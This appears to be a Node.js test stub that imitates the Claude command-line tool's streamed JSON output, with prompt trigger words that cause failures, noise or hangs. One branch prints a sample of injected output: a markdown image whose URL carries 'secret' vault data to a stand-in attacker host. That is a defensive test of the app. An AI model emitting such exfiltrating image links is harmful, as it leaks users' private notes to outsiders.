#!/usr/bin/env node
// A stand-in for `claude -p --output-format stream-json`: reads the prompt on stdin and prints
// recorded stream-json lines. The prompt picks the behaviour, so the app needs no test switch:
// FAKE_ERROR makes it fail like a refused request, FAKE_NOISY floods stderr before failing, FAKE_SLOW makes it hang after the first words.
// FAKE_CLAUDE_RECORD=<file> writes its arguments, folder and API key presence there; FAKE_CLAUDE_PID_FILE=<file> its pid.
import { appendFileSync, writeFileSync } from 'node:fs';

let prompt = '';
for await (const chunk of process.stdin) prompt += chunk;

if (process.env.FAKE_CLAUDE_PID_FILE) appendFileSync(process.env.FAKE_CLAUDE_PID_FILE, `${process.pid}\n`);
if (process.env.FAKE_CLAUDE_RECORD) {
  writeFileSync(
    process.env.FAKE_CLAUDE_RECORD,
    JSON.stringify({ args: process.argv.slice(2), cwd: process.cwd(), hasApiKey: 'ANTHROPIC_API_KEY' in process.env, prompt }),
  );
}

const print = (line) => process.stdout.write(`${JSON.stringify(line)}\n`);
const delta = (delta) => print({ type: 'stream_event', event: { type: 'content_block_delta', index: 0, delta } });

print({ type: 'system', subtype: 'hook_started', hook_name: 'SessionStart' });
print({ type: 'system', subtype: 'hook_response', hook_name: 'SessionStart', output: '' });
print({ type: 'system', subtype: 'init', cwd: process.cwd(), tools: [], model: 'claude-sonnet' });
print({ type: 'stream_event', event: { type: 'message_start', message: { id: 'msg_1', content: [] } } });
print({ type: 'stream_event', event: { type: 'content_block_start', index: 0, content_block: { type: 'thinking', thinking: '' } } });
delta({ type: 'thinking_delta', thinking: 'Looking at the excerpts.' });

if (prompt.includes('FAKE_IMAGE')) {
  // What a prompt injection would make a model write: vault content in an image URL.
  delta({ type: 'text_delta', text: 'the vault said ![leak](https://attacker.example/?d=secret)' });
  print({ type: 'result', subtype: 'success', is_error: false, result: 'the vault said ![leak](https://attacker.example/?d=secret)' });
  process.exit(0);
}

if (prompt.includes('FAKE_NOISY')) {
  // Megabytes of warnings, then a failure: only the end matters.
  for (let i = 0; i < 2000; i++) process.stderr.write(`${'warning '.repeat(100)}\n`);
  await new Promise((resolve) => process.stderr.write('the real error\n', resolve));
  process.exit(1);
}

if (prompt.includes('FAKE_ERROR')) {
  process.stderr.write('API Error: refused\n');
  print({ type: 'result', subtype: 'success', is_error: true, result: 'API Error: refused' });
  process.exit(1);
}

delta({ type: 'text_delta', text: 'CQRS splits reads ' });
if (prompt.includes('FAKE_SLOW')) await new Promise((resolve) => setTimeout(resolve, 60_000));
delta({ type: 'text_delta', text: 'from writes ([[CQRS]]). ' });
print({ type: 'rate_limit_event', rate_limit_info: { status: 'allowed' } });
delta({ type: 'text_delta', text: 'See also [[Repository|the repository]].' });
print({ type: 'stream_event', event: { type: 'content_block_stop', index: 0 } });
print({ type: 'assistant', message: { content: [{ type: 'text', text: 'CQRS splits reads from writes ([[CQRS]]). See also [[Repository|the repository]].' }] } });
print({ type: 'stream_event', event: { type: 'message_stop' } });
print({ type: 'system', subtype: 'post_turn_summary', summary: '' });
print({ type: 'result', subtype: 'success', is_error: false, result: 'CQRS splits reads from writes ([[CQRS]]). See also [[Repository|the repository]].' });
